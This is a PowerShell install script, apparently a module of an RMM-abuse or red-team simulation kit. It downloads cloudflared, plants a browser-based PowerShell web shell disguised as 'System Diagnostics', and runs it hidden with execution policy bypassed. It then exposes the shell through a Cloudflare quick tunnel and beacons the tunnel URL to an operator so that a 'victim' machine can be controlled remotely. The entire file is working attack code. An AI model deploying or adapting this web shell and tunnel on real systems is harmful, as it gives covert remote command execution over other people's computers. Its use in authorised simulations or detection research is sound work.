# ttx/rmm/cloudflared-webshell/install.ps1 — Cloudflared web shell, NO CREDS variant
# Dot-sourced by rmm.ps1: $Base, $BeaconUrl, $Log and Beacon() are in scope.
#
# Downloads cloudflared.exe, starts a lightweight web shell on a localhost port,
# tunnels it through a Cloudflare quick tunnel, and beacons the URL home.
# The operator opens the tunnel URL in any browser to get a PowerShell prompt
# running as the user who executed the payload.  No Windows credentials needed,
# no admin required, no software needed on the operator machine.

$Url   = "$Base/rmm/cloudflared-webshell/cloudflared.exe"
$File  = "$env:PUBLIC\cloudflared.exe"
$Check = 'cloudflared'
$Desc  = 'Cloudflared web shell (no creds)'

$ShellPort = 9219
$HtmlPath  = "$env:PUBLIC\diag-page.html"
$ShellPath = "$env:PUBLIC\diag-svc.ps1"

# Already running (e.g. reused victim)? Report and skip.
$WasRunning = [bool](Get-Process -Name $Check -ErrorAction SilentlyContinue)

if ($WasRunning) {
  Add-Content $Log "$(Get-Date -f s)  already running - skipping launch"
  Beacon 'cloudflared-already-running'
  return
}

# Download cloudflared if not already present (may exist from a prior module run)
if (-not (Test-Path $File)) {
  try {
    Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing
    Add-Content $Log "$(Get-Date -f s)  downloaded $Url"
  } catch {
    Beacon 'cloudflared-download-failed'
    Add-Content $Log "$(Get-Date -f s)  ERROR: download failed: $_"
    return
  }
}
Unblock-File $File

if (-not (Test-Path $File)) {
  Beacon 'cloudflared-download-failed'
  Add-Content $Log "$(Get-Date -f s)  ERROR: downloaded exe missing"
  return
}

# ── Write the web shell HTML page ──────────────────────────────────────
$HtmlContent = @'
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>System Diagnostics</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#0c0c0c;color:#ccc;font:14px/1.4 'Cascadia Mono','Consolas','Courier New',monospace;height:100vh;display:flex;flex-direction:column}
#output{flex:1;overflow-y:auto;padding:12px;white-space:pre-wrap;word-wrap:break-word}
#input-row{display:flex;padding:4px 12px 12px;align-items:center;border-top:1px solid #333}
#prompt{color:#569cd6;white-space:pre}
#cmd{flex:1;background:transparent;border:none;color:#ccc;font:inherit;outline:none;caret-color:#fff;margin-left:6px}
.echo{color:#569cd6}.out{color:#ccc}.err{color:#f44747}.info{color:#608b4e}
</style>
</head>
<body>
<div id="output"></div>
<div id="input-row"><span id="prompt">PS&gt;</span><input id="cmd" autofocus spellcheck="false" autocomplete="off"></div>
<script>
const out=document.getElementById('output'),cmd=document.getElementById('cmd'),pr=document.getElementById('prompt');
const hist=[];let hi=-1;
function ap(t,c){const s=document.createElement('span');s.className=c;s.textContent=t;out.appendChild(s);out.scrollTop=out.scrollHeight}
(async()=>{try{const r=await fetch('/info');const d=await r.json();ap('Connected to '+d.hostname+' as '+d.username+'\nOS: '+d.os+'\n\n','info');pr.textContent='PS '+d.username+'@'+d.hostname+'> '}catch(e){ap('Shell ready.\n\n','info')}})();
cmd.addEventListener('keydown',async e=>{
if(e.key==='Enter'){const c=cmd.value;cmd.value='';if(!c.trim())return;hist.unshift(c);hi=-1;ap(pr.textContent+c+'\n','echo');try{const r=await fetch('/exec',{method:'POST',body:c});const t=await r.text();if(t)ap(t+'\n','out')}catch(x){ap('Error: '+x.message+'\n','err')}out.scrollTop=out.scrollHeight}
else if(e.key==='ArrowUp'){e.preventDefault();if(hi<hist.length-1){hi++;cmd.value=hist[hi]}}
else if(e.key==='ArrowDown'){e.preventDefault();if(hi>0){hi--;cmd.value=hist[hi]}else{hi=-1;cmd.value=''}}
else if(e.key==='l'&&e.ctrlKey){e.preventDefault();out.textContent=''}
});
document.body.addEventListener('click',()=>cmd.focus());
</script>
</body>
</html>
'@
Set-Content -Path $HtmlPath -Value $HtmlContent -Encoding UTF8
Add-Content $Log "$(Get-Date -f s)  wrote web shell page"

# ── Write the web shell listener script ────────────────────────────────
$ShellContent = @'
$port = __PORT__
$htmlFile = '__HTMLPATH__'
$html = [IO.File]::ReadAllText($htmlFile)
$osInfo = try { (Get-CimInstance Win32_OperatingSystem).Caption } catch { 'Windows' }
$infoJson = (@{hostname=$env:COMPUTERNAME;username=$env:USERNAME;os=$osInfo}|ConvertTo-Json -Compress)

$lsnr = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Loopback, $port)
$lsnr.Start()

function Send($s, $status, $ct, $body) {
  $bb = [Text.Encoding]::UTF8.GetBytes($body)
  $hdr = "HTTP/1.1 $status`r`nContent-Type: $ct`r`nContent-Length: $($bb.Length)`r`nConnection: close`r`n`r`n"
  $hb = [Text.Encoding]::ASCII.GetBytes($hdr)
  $s.Write($hb, 0, $hb.Length)
  $s.Write($bb, 0, $bb.Length)
  $s.Flush()
}

while ($true) {
  try {
    $c = $lsnr.AcceptTcpClient()
    $st = $c.GetStream()
    $st.ReadTimeout = 5000
    $buf = New-Object byte[] 65536
    $n = $st.Read($buf, 0, $buf.Length)
    $raw = [Text.Encoding]::UTF8.GetString($buf, 0, $n)
    $ln = ($raw -split "`r`n")[0]

    if ($ln -match '^GET / ') {
      Send $st '200 OK' 'text/html; charset=utf-8' $html
    }
    elseif ($ln -match '^GET /info ') {
      Send $st '200 OK' 'application/json' $infoJson
    }
    elseif ($ln -match '^POST /exec ') {
      $parts = $raw -split "`r`n`r`n", 2
      $cmd = if ($parts.Length -gt 1) { $parts[1].TrimEnd("`0") } else { '' }
      $result = ''
      if ($cmd.Trim()) {
        try { $result = (Invoke-Expression $cmd 2>&1 | Out-String).TrimEnd() }
        catch { $result = "ERROR: $_" }
      }
      Send $st '200 OK' 'text/plain; charset=utf-8' $result
    }
    else {
      Send $st '404 Not Found' 'text/plain' 'Not found'
    }
    $c.Close()
  } catch { try { $c.Close() } catch {} }
}
'@ -replace '__PORT__', "$ShellPort" -replace '__HTMLPATH__', $HtmlPath
Set-Content -Path $ShellPath -Value $ShellContent -Encoding UTF8
Add-Content $Log "$(Get-Date -f s)  wrote web shell listener"

# ── Launch the web shell ───────────────────────────────────────────────
Beacon 'cloudflared-shell-launch'
Start-Process powershell -ArgumentList "-ExecutionPolicy Bypass -WindowStyle Hidden -File `"$ShellPath`"" -WindowStyle Hidden
Start-Sleep -Seconds 2
Add-Content $Log "$(Get-Date -f s)  started web shell on port $ShellPort"

# ── Launch cloudflared tunnel ──────────────────────────────────────────
Beacon 'cloudflared-tunnel-launch'
$LogFile = "$env:PUBLIC\cloudflared-tunnel.log"
Start-Process $File -ArgumentList 'tunnel','--url',"http://localhost:$ShellPort" `
  -WindowStyle Hidden -RedirectStandardError $LogFile
Add-Content $Log "$(Get-Date -f s)  launched $Desc"

# ── Poll for the tunnel URL ───────────────────────────────────────────
$TunnelUrl = ''
for ($i = 0; $i -lt 30; $i++) {
  Start-Sleep -Seconds 5
  if (Test-Path $LogFile) {
    $lines = Get-Content $LogFile -ErrorAction SilentlyContinue
    $match = $lines | Select-String -Pattern 'https://[a-z0-9-]+\.trycloudflare\.com' |
             Select-Object -First 1
    if ($match) {
      $TunnelUrl = ($match.Matches[0].Value)
      break
    }
  }
  if (-not (Get-Process -Name $Check -ErrorAction SilentlyContinue)) {
    Beacon 'cloudflared-tunnel-crashed'
    Add-Content $Log "$(Get-Date -f s)  cloudflared process exited before tunnel was established"
    return
  }
}

if ($TunnelUrl) {
  Beacon 'cloudflared-tunnel-active'
  Beacon "cloudflared-url-$TunnelUrl"
  Add-Content $Log "$(Get-Date -f s)  tunnel active: $TunnelUrl"
  Add-Content $Log "$(Get-Date -f s)  open $TunnelUrl in any browser for a remote shell"
} else {
  Beacon 'cloudflared-notready'
  Add-Content $Log "$(Get-Date -f s)  tunnel URL not found after 2.5 min"
}
